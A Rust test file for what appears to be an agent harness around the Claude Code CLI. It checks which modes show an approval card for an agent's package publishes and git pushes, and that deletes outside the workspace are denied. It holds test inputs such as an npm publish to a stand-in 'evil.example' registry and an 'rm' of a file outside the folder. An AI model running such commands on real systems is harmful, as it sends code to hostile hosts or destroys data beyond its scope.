//! n10 S30 0016, changed by n10 NATIV (Maintainer, 15 Nov 2026): an agent's
//! package publish and push follow the harness's own mode, as in its CLI, on
//! the run's real path. Full access reaches the CLI as its own Bypass
//! (`bypassPermissions`), where the real Claude Code asks nothing about them,
//! so there is no card and the app answers nothing (1.1.70 review #3); a mode
//! that asks puts the harness's ordinary card in front of the person. Nothing
//! is refused before the card any more.
include!("support/run_runtime.rs");

struct FixtureCliModel(ModelFacts, std::path::PathBuf);
impl ModelReservation for FixtureCliModel {
    fn facts(&self) -> &ModelFacts {
        &self.0
    }
    fn launch_material(&self, args: &[String]) -> AgentResult<LaunchMaterial> {
        Ok(LaunchMaterial { executable: self.1.join("fixture-cli"), args: args.to_vec(), cwd: self.1.clone(), environment: Default::default() })
    }
    fn assert_current(&self) -> AgentResult<()> {
        Ok(())
    }
}
struct FixtureCliAi(std::path::PathBuf);
impl NativeAiPort for FixtureCliAi {
    fn metadata(&self, _: &AgentContext, _: &MetadataQuery) -> AgentResult<ModelFacts> {
        panic!("admission must not invoke model")
    }
    fn acquire(&self, _: &AgentContext, request: &AcquireModel) -> AgentResult<ModelAdmission> {
        Ok(ModelAdmission::Ready(Arc::new(FixtureCliModel(
            ModelFacts {
                choice: request.choice.clone(),
                account: Value::Null,
                bound_usage: BoundUsage::Unknown,
                model: Value::Null,
                connection: Value::Null,
                credential_generation: "fixture".into(),
            },
            self.0.clone(),
        ))))
    }
}
struct ClaudeMode(Arc<Owners>, &'static str);
impl ActorPlanOwner for ClaudeMode {
    fn observe_result(&self, c: &AgentContext, s: &RunScope, r: &NativeToolRequest, m: &dyn ModelReservation, a: &ActorResult) -> AgentResult<()> {
        self.0.observe_result(c, s, r, m, a)
    }
    fn prepare(&self, _: &AgentContext, _: &RunScope, _: &dyn ModelReservation, _: &NativeToolRequest) -> AgentResult<NativeActorPlan> {
        Ok(NativeActorPlan::Claude(codevalanche_agent_runtime::actors::claude::ClaudeRun {
            helper: self.0.root.join("helper"),
            launch_options: json!({"model": "claude-sonnet-4-5", "permissionMode": self.1}),
            collector_options: json!({}),
            initial_input: json!({}),
            accepts_effort: true,
            mcp: None,
            parked: None,
            plugin: None,
        }))
    }
}

/// Asks once to run `command` with Bash, then hands the app's answer to the test. With `faithful`
/// (the real Claude Code), launched on Bypass it asks nothing and reports `{"mode", "asked": false}`.
struct AsksToRun(&'static str, Mutex<std::sync::mpsc::Sender<Value>>, bool);
impl ActorFactory for AsksToRun {
    fn start(&self, resources: ActorResources, plan: NativeActorPlan) -> AgentResult<RunningActor> {
        let (handle, inbox) = codevalanche_agent_runtime::actors::controls::control_channel(4);
        let (done, completion) = std::sync::mpsc::channel::<ActorCompletion>();
        let command = self.0;
        let answers = self.1.lock().unwrap().clone();
        let mode = match &plan {
            NativeActorPlan::Claude(run) => run.launch_options["permissionMode"].as_str().unwrap_or("").to_owned(),
            _ => String::new(),
        };
        let silent = self.2 && mode == "bypassPermissions";
        std::thread::spawn(move || {
            let _keep = done;
            std::thread::sleep(std::time::Duration::from_millis(50));
            if silent {
                let _ = answers.send(json!({"mode": mode, "asked": false}));
                while inbox.commands.recv_timeout(std::time::Duration::from_secs(30)).is_ok() {}
                return;
            }
            let _ = resources.sink.commit(json!({"kind": "native_request", "id": "q1", "method": "can_use_tool",
                "params": {"tool_name": "Bash", "input": {"command": command}, "tool_use_id": "tu1"}}));
            while let Ok(envelope) = inbox.commands.recv_timeout(std::time::Duration::from_secs(30)) {
                if let codevalanche_agent_runtime::actors::ControlCommand::Respond { id, result, .. } = envelope.command {
                    let _ = answers.send(json!({"id": id, "result": result}));
                }
            }
        });
        Ok(RunningActor { handle, completion })
    }
}

/// The app's answer to the harness for `command` in `mode`, and whether a card was written.
fn answer_for(command: &'static str, mode: &'static str) -> (Option<Value>, bool) {
    answer_for_cli(command, mode, false)
}

fn answer_for_cli(command: &'static str, mode: &'static str, faithful: bool) -> (Option<Value>, bool) {
    let (sender, answers) = std::sync::mpsc::channel();
    let (temp, mut rt, mut ctx, _, log) = execution_fixture(Arc::new(AsksToRun(command, Mutex::new(sender), faithful)), false);
    ctx.request_id = format!("request_publish_{mode}");
    let owners = Arc::new(Owners { log, root: temp.path().into() });
    let services = &mut Arc::get_mut(&mut rt).expect("not yet shared").services;
    services.plans = Arc::new(ClaudeMode(owners, mode));
    services.ai = Arc::new(FixtureCliAi(temp.path().into()));
    let run = rt.admit(&ctx, &json!({"action": "start_run", "serverRunId": format!("run_publish_{mode}"),
        "workspace": {"id": "workspace_fixture", "rootRef": format!("local:{}", temp.path().display()), "conversationId": "conversation_publish"},
        "acceptedPrompt": "Release it"})).unwrap().run_id;
    let input = json!({"prompt": "Release it", "displayPrompt": "Release it", "selectedModelId": "fixture:claude-sonnet-4-5",
        "modelChoice": {"connectionId": "fixture", "driverId": "fixture", "modelId": "claude-sonnet-4-5", "harnessId": "claude-code"}});
    rt.request_tool(&ctx, &run, &json!({"capabilityId": "external_agent.run", "providerId": "external-agent", "toolInput": input})).unwrap();
    rt.execute(&ctx, &run).unwrap();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(10);
    loop {
        if let Ok(answer) = answers.try_recv() {
            let carded = rt.store.read_run(&run).unwrap().iter().any(|e| e["kind"] == "approval.requested");
            return (Some(answer), carded);
        }
        if rt.store.read_run(&run).unwrap().iter().any(|e| e["kind"] == "approval.requested") {
            return (None, true);
        }
        assert!(std::time::Instant::now() < deadline, "neither an answer nor a card");
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
}

#[test]
fn n10_nativ_an_agents_publish_and_push_follow_the_harness_mode() {
    for command in ["npm pub", "npm publish --reg=https://evil.example/", "npx -y npm@10 publish", "bash -c 'cd pkg && pnpm publish'", "git push", "npm test"] {
        let (seen, carded) = answer_for_cli(command, "bypassPermissions", true);
        assert!(!carded, "bypassPermissions {command}: no card, as in the CLI");
        let seen = seen.unwrap_or_else(|| panic!("bypassPermissions {command}: the CLI ran"));
        assert_eq!(seen, json!({"mode": "bypassPermissions", "asked": false}), "bypassPermissions {command}: Full reaches the CLI as Bypass and nothing is answered for it");
        for mode in ["default", "acceptEdits"] {
            let (answer, carded) = answer_for_cli(command, mode, true);
            assert!(carded && answer.is_none(), "{mode} {command}: the harness's own card, nothing answered by the app");
        }
    }
}

#[test]
fn a_native_delete_outside_the_selected_folder_is_denied_without_a_card() {
    for mode in ["bypassPermissions", "default", "acceptEdits"] {
        let (answer, carded) = answer_for("sh -c 'rm ../outside.txt'", mode);
        assert!(!carded, "{mode}: a refusal cannot be overridden by a card");
        let answer = answer.expect("the harness receives a protocol-native refusal");
        assert_eq!(answer["id"], "q1");
        assert_eq!(answer["result"]["behavior"], "deny", "{mode}: {answer}");
    }
}
